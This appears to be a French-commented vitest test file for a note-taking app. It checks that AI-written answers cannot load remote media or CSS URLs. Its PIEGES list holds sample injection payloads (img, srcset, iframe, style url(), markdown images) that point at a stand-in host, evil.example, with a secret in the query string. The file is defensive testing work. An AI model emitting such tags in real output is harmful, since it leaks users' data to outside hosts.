/**
 * audit 0.3.8 (sécurité n°3) : une réponse de l'IA ne doit jamais charger d'elle-même une adresse
 * (image, vidéo, son, cadre, style avec url(), srcset…), ni à l'affichage ni une fois insérée dans la note.
 * Seuls les marqueurs [img:N] (objets de la note) redeviennent des médias.
 */
import { describe, it, expect } from 'vitest'
import type { JSONContent } from '@tiptap/core'
import { parseAnswer, previewHtml, restore, slimNodes, toHtml, type Objs } from '../src/ai/markers'
import { renderInto, answerHtml, answerFragment } from '../src/ai/render'

const EVIL = 'https://evil.example/x.png?d=SECRET'
const PIEGES = [
  `<p>Voici.</p><img src="${EVIL}">`,
  `<p>Voici <img src="${EVIL}"> la suite.</p>`,
  `<ul><li><p>un</p><img src="${EVIL}"></li></ul>`,
  `<table><tr><td><img src="${EVIL}"></td></tr></table>`,
  `<p>x</p><img srcset="${EVIL} 1x">`,
  `<p>x</p><picture><source srcset="${EVIL}"><img src="${EVIL}"></picture>`,
  `<p>x</p><video src="${EVIL}"></video>`,
  `<p>x</p><video><source src="${EVIL}"></video>`,
  `<p>x</p><audio src="${EVIL}"></audio>`,
  `<p>x</p><iframe src="${EVIL}"></iframe>`,
  `<p>x</p><object data="${EVIL}"></object>`,
  `<p>x</p><embed src="${EVIL}">`,
  `<p style="background:url(${EVIL})">x</p>`,
  `<p><span style="background-image:url('${EVIL}')">x</span></p>`,
  `<p>x</p><svg><image href="${EVIL}"/></svg>`,
  `<p>x</p><div class="rawhtml"><img src="${EVIL}"></div>`,
  `<p>x</p><figure class="drawing"><img src="${EVIL}"></figure>`,
  `<p>Voici.</p>\n\n![a](${EVIL})`,
]

const walk = (ns: JSONContent[], f: (n: JSONContent) => void) => ns.forEach((n) => { f(n); if (n.content) walk(n.content, f) })
const noEvil = (html: string) => expect(html).not.toContain('evil.example')
/** aucune adresse piégée dans un attribut (en texte simple, elle ne se charge pas) */
const noEvilAttr = (root: Element) => { for (const el of root.querySelectorAll('*')) for (const a of el.attributes) expect(a.value).not.toContain('evil.example') }

describe('audit 0.3.8 : aucun média écrit par l’IA', () => {
  it('parseAnswer ne garde aucun nœud média, quel que soit le piège', () => {
    for (const t of PIEGES) {
      const blocks = parseAnswer(t)
      walk(blocks, (n) => {
        expect(['image', 'imageRow', 'drawing', 'video', 'youtube', 'rawHtml', 'pdfAttachment']).not.toContain(n.type)
        noEvil(JSON.stringify(n.attrs ?? {}) + JSON.stringify(n.marks ?? []))
      })
    }
  })

  it('affichage au fil de l’eau (renderInto) : ni balise média ni adresse chargée', () => {
    for (const t of PIEGES) {
      for (const paint of [(b: JSONContent[]) => previewHtml(b, { list: [] }), (b: JSONContent[]) => answerHtml(b, { list: [] })]) {
        const div = document.createElement('div')
        renderInto(div, t, paint)
        expect(div.querySelector('img,video,audio,source,iframe,object,embed,picture,svg,image')).toBeNull()
        noEvilAttr(div)
      }
    }
  })

  it('la réponse insérée dans la note ne contient pas l’image piégée', () => {
    const objs: Objs = { list: [] }
    const stats = { dropped: 0 }
    const nodes = restore(parseAnswer(`<p>Voici.</p><img src="${EVIL}"><p>Le logo <img src="${EVIL}"> est ici.</p>`, stats), objs, new Set())
    noEvil(JSON.stringify(nodes))
    // audit 0.3.8 bis (M3) : l'avertissement va dans le panneau (compté), pas dans la note ni au milieu d'une phrase
    expect(JSON.stringify(nodes)).not.toContain('retiré')
    expect(stats.dropped).toBe(2)
    expect(JSON.stringify(nodes)).toContain('Le logo ')
  })

  it('les images de la note, par leurs marqueurs, reviennent intactes', () => {
    const objs: Objs = { list: [] }
    const slim = slimNodes([{ type: 'paragraph', content: [{ type: 'text', text: 'a' }] }, { type: 'image', attrs: { src: 'asset:img1', alt: 'capture' } }], objs)
    const html = toHtml(slim) + `<img src="${EVIL}">`
    const nodes = restore(parseAnswer(html), objs, new Set())
    const imgs: JSONContent[] = []
    walk(nodes, (n) => { if (n.type === 'image') imgs.push(n) })
    expect(imgs.map((n) => n.attrs!.src)).toEqual(['asset:img1'])
  })

  it('un lien cliquable reste (aucun chargement sans clic)', () => {
    const div = document.createElement('div')
    renderInto(div, '<p>Voir <a href="https://exemple.fr/doc">la doc</a>.</p>', (b) => previewHtml(b, { list: [] }))
    expect(div.querySelector('a')?.getAttribute('href')).toBe('https://exemple.fr/doc')
  })

  it('answerFragment retire aussi ce que le nettoyeur commun garde (img https, video)', () => {
    const f = answerFragment(`<p style="color:red">ok</p><img src="${EVIL}"><video src="${EVIL}" poster="${EVIL}"></video><audio src="${EVIL}"></audio>`)
    const d = document.createElement('div')
    d.append(f)
    noEvil(d.innerHTML)
    expect(d.querySelector('p')?.getAttribute('style')).toBe('color: red')
  })
})
